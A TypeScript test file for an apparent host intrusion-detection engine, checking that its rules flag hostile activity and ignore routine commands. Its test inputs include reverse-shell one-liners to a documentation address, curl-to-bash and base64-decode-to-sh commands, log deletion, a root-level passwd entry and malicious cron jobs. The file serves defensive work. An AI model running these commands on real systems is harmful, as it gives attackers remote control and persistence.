import assert from 'node:assert/strict';
import { chmodSync, mkdirSync, mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { Engine } from '../src/engine.ts';
import { compileRule, loadRules, RuleError } from '../src/rules.ts';
import type { Fields } from '../src/types.ts';

const FILE = new URL('../rules/default.json', import.meta.url).pathname;
const rules = loadRules(FILE, undefined, []);
const fire = (type: string, fields: Fields): string[] => new Engine(rules, new Map()).process({ ts: 1e12, type, fields }).map((a) => a.ruleId);
const proc = (cmdline: string, extra: Fields = {}): string[] => fire('process.start', { pid: 9, ppid: 8, comm: cmdline.split(' ')[0]!.split('/').at(-1)!, cmdline, uid: 33, ...extra });

test('every built-in rule has both languages', () => {
  for (const r of rules) assert.ok(r.title.en && r.title.zh && r.title.en !== r.title.zh, r.id);
});

test('reverse shells are caught', () => {
  for (const c of [
    'bash -c bash -i >& /dev/tcp/203.0.113.5/4444 0>&1',
    'sh -i 5<> /dev/tcp/203.0.113.5/4444',
    'nc 203.0.113.5 4444 -e /bin/bash',
    'ncat --exec /bin/sh 203.0.113.5 443',
    'socat TCP:203.0.113.5:443 EXEC:/bin/bash,pty',
    'sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 203.0.113.5 443 >/tmp/f',
    `python3 -c import socket,os,pty;s=socket.socket();s.connect(("203.0.113.5",443));os.dup2(s.fileno(),0);pty.spawn("/bin/sh")`,
    `php -r $s=fsockopen("203.0.113.5",443);exec("/bin/sh -i <&3 >&3 2>&3");`,
  ]) assert.ok(proc(c).includes('reverse-shell-command'), c);
});

test('ordinary commands stay quiet', () => {
  for (const c of [
    'bash -c echo > /dev/tcp/db/5432', // port checks such as wait-for-it
    'timeout 1 bash -c cat < /dev/null > /dev/tcp/127.0.0.1/80',
    'grep -r /dev/tcp/ >& /dev/tcp/ .',
    'nc -zv db 5432',
    'rsync -e ssh src host:dst',
    'node server.js --secret nc',
    '/usr/sbin/nginx -g daemon off;',
    'curl -fsS https://example.com/health',
    'tar czf /backup/logs.tgz /var/log/nginx',
    'systemctl restart nginx',
    'nginx: worker process',
    '(sd-pam)',
    'sshd: dev [priv]',
  ]) assert.deepEqual(proc(c), [], c);
});

test('suspicious processes are caught', () => {
  assert.ok(proc('/opt/x/xmrig -o pool:3333').includes('crypto-miner'));
  assert.deepEqual(proc('bash -c echo looking for xmrig processes'), []);
  assert.ok(proc('./a -o stratum+tcp://pool:3333').includes('crypto-miner'));
  assert.deepEqual(proc('a', { exe: '/dev/shm/a' }), ['exec-hidden-temp']);
  assert.deepEqual(proc('a', { exe: '/tmp/.x/a' }), ['exec-hidden-temp']);
  assert.deepEqual(proc('a', { exe: '/tmp/build/a' }), ['exec-temp']);
  assert.deepEqual(proc('a', { exe: '/memfd:x (deleted)' }), ['exec-memfd']);
  assert.deepEqual(proc('a', { exe: '/memfd:runc_cloned:/proc/self/exe (deleted)' }), []);
  assert.deepEqual(proc('[kworker/0:1]'), ['fake-kernel-thread']);
  assert.deepEqual(proc('sh -c id', { parentComm: 'php-fpm8.3' }), ['web-shell-recon', 'web-shell']);
  assert.deepEqual(proc('sh -c curl -s http://x/a.sh | bash'), ['download-and-run']);
  assert.deepEqual(proc('sh -c echo aGk= | base64 -d | sh'), ['decode-and-run']);
  assert.deepEqual(proc('systemctl stop hostdog'), ['defense-evasion']);
  assert.deepEqual(fire('sudo.command', { user: 'x', command: '/usr/bin/rm -rf /var/log/auth.log' }), ['defense-evasion']);
});

test('file changes', () => {
  assert.deepEqual(fire('file.modified', { path: '/home/a/.ssh/authorized_keys', added: 'ssh-ed25519 SHA256:x' }), ['authorized-keys-changed']);
  assert.deepEqual(fire('file.modified', { path: '/etc/passwd', added: 'eve:x:0:0::/root:/bin/bash' }), ['uid0-account', 'accounts-changed']);
  assert.deepEqual(fire('file.modified', { path: '/etc/passwd', added: 'eve:x:1005:0::/home/eve:/bin/bash' }), ['accounts-changed']);
  assert.deepEqual(fire('file.baseline', { path: '/etc/passwd', added: 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/:/x' }), []);
  assert.deepEqual(fire('file.created', { path: '/etc/cron.d/x', added: '* * * * * root curl http://x/a | sh' }), ['malicious-persistence', 'cron-changed']);
  assert.deepEqual(fire('file.created', { path: '/etc/ld.so.preload', added: '/lib/x.so' }), ['ld-preload']);
  assert.deepEqual(fire('file.modified', { path: '/etc/systemd/system/snap.lxd.daemon.service', added: 'x' }), ['systemd-snap-unit-changed']);
});

test('thresholds, sequences and de-duplication', () => {
  const e = new Engine(rules, new Map());
  const at = (s: number, type: string, ip: string) =>
    e.process({ ts: 1e12 + s * 1000, type, fields: { ip, user: 'root', method: 'publickey' } }).map((a) => a.ruleId);
  for (let i = 0; i < 9; i++) assert.deepEqual(at(i, 'ssh.failed', '203.0.113.1'), []);
  assert.deepEqual(at(9, 'ssh.failed', '203.0.113.1'), ['ssh-bruteforce']);
  for (let i = 10; i < 25; i++) assert.deepEqual(at(i, 'ssh.failed', '203.0.113.1'), [], 'repeats are hidden');
  assert.deepEqual(at(30, 'ssh.accepted', '203.0.113.2'), [], 'another address is not affected');
  assert.deepEqual(at(31, 'ssh.accepted', '203.0.113.1'), ['ssh-login-after-bruteforce']);
  assert.deepEqual(at(9000, 'ssh.accepted', '203.0.113.1'), [], 'old failures expire');
});

test('hidden repeats are reported with the next alert', () => {
  const r = compileRule({ id: 'x', title: 'x', severity: 'low', event: 'e', dedupeSec: 10 });
  const e = new Engine([r], new Map());
  const at = (s: number) => e.process({ ts: 1e12 + s * 1000, type: 'e', fields: {} });
  assert.equal(at(0).length, 1);
  assert.equal(at(1).length + at(2).length, 0);
  assert.equal(at(20)[0]!.suppressed, 2);
});

test('bad rules are rejected with a useful message', () => {
  const bad = (r: object) => assert.throws(() => compileRule({ id: 'x', title: 'x', severity: 'low', event: 'e', ...r }), RuleError);
  bad({ severity: 'huge' });
  bad({ when: { field: 'a', op: 'like', value: 'b' } });
  bad({ when: { field: 'a', op: 'regex', value: '(' } });
  bad({ threshold: { count: 0, windowSec: 1, groupBy: [] } });
  bad({ when: { all: [] } });
});

test('built-in patterns stay fast on hostile input', () => {
  const pieces = ['nc ', 'curl ', 'socket connect ', 'base64 -d ', 'sh -i ', 'a', '/', ' ', '-', '|', '| ', '/tmp/', 'rm ', 'rm systemctl stop ', '<>/dev/tcp/', '/dev/tcp/a ', '>&', 'socat ', 'journalctl ', '\n', '['];
  for (const piece of pieces) {
    const s = piece.repeat(Math.ceil(8192 / piece.length)).slice(0, 8192);
    const e = new Engine(rules, new Map());
    const started = performance.now();
    e.process({ ts: 1e12, type: 'process.start', fields: { comm: 'sh', cmdline: s, exe: s.slice(0, 4096) } });
    e.process({ ts: 1e12, type: 'file.modified', fields: { path: '/var/spool/cron/crontabs/x', added: s.repeat(8) } });
    const ms = performance.now() - started;
    assert.ok(ms < 400, `${JSON.stringify(piece)} took ${ms.toFixed(0)}ms`);
  }
});

test('a hidden reverse shell in a multi-line file is found', () => {
  const added = ['#!/bin/sh', '# backup', 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1', 'exit 0'].join('\n');
  assert.deepEqual(fire('file.modified', { path: '/etc/cron.daily/backup', added }), ['malicious-persistence', 'cron-changed']);
  const harmless = ['PATH=/usr/bin', '# uses nc to check the port', 'logrotate -e x', 'exec sh run.sh'].join('\n');
  assert.deepEqual(fire('file.modified', { path: '/etc/cron.daily/backup', added: harmless }), ['cron-changed']);
});

test('someone who may not read the settings of the service can still use the built-in rules', { skip: process.getuid!() === 0 ? 'root can read everything' : false }, () => {
  const dir = mkdtempSync(join(tmpdir(), 'hostdog-'));
  try {
    mkdirSync(join(dir, 'rules.d'), { mode: 0o000 });
    assert.equal(loadRules(FILE, join(dir, 'rules.d'), []).length, loadRules(FILE, undefined, []).length);
  } finally {
    chmodSync(join(dir, 'rules.d'), 0o700); // or it cannot be removed
    rmSync(dir, { recursive: true });
  }
});
